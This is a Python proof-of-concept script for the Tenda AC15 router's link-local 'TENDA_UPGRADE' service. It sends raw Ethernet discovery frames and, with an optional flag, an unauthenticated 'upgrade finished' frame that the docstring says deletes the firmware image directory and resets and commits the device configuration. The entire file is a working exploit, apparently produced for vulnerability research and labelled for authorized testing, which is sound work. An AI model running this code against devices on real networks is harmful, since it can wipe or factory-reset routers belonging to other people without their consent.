#!/usr/bin/env python3
"""B13-30 PoC - Tenda AC15 V15.03.1.17 link-local "TENDA_UPGRADE" service (bin/tendaupload).

Sends the 1116-byte discovery frame the daemon listens for on br0 (EtherType 0x5151, raw Ethernet,
not UDP) and prints the device's reply. Needs root on Linux (AF_PACKET) and an interface on the LAN.
For authorized testing on a device you own.

  python3 tendaupload_probe.py eth0              # discovery only (type 1) -> prints the reply
  python3 tendaupload_probe.py eth0 --finish     # also sends the type-4 "upgrade finished" frame on
                                                 # EtherType 0x5252: STATE-CHANGING on a real device
                                                 # (rm -fr /var/image, set_default=1, CommitCfm)
"""
import argparse, socket, struct


def frame(ethertype, cmdtype, flag=1, src=b"\x02\x11\x22\x33\x44\x55"):
    f = bytearray(1116)
    f[0:6] = b"\xff" * 6                 # dst: broadcast
    f[6:12] = src                        # src: our MAC
    f[12:14] = struct.pack(">H", ethertype)
    f[14:28] = b"TENDA_UPGRADE\x00"      # magic
    f[46:48] = b"\x00\x00"               # port (unused)
    f[48:50] = struct.pack(">H", cmdtype)
    f[52:54] = struct.pack(">H", flag)
    return bytes(f)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("iface")
    ap.add_argument("--finish", action="store_true")
    ap.add_argument("--timeout", type=float, default=3.0)
    a = ap.parse_args()

    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x5151))
    s.bind((a.iface, 0x5151))
    s.settimeout(a.timeout)
    s.send(frame(0x5151, 1))
    try:
        data = s.recv(2048)
        print("reply: len=%d ethertype=0x%s type=%s magic=%r" % (len(data), data[12:14].hex(), data[48:50].hex(), data[14:27]))
    except socket.timeout:
        print("no reply within %.1f s" % a.timeout)
    if a.finish:
        s2 = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x5252))
        s2.bind((a.iface, 0x5252))
        s2.send(frame(0x5252, 4))
        print("sent type-4 frame on EtherType 0x5252")


if __name__ == "__main__":
    main()
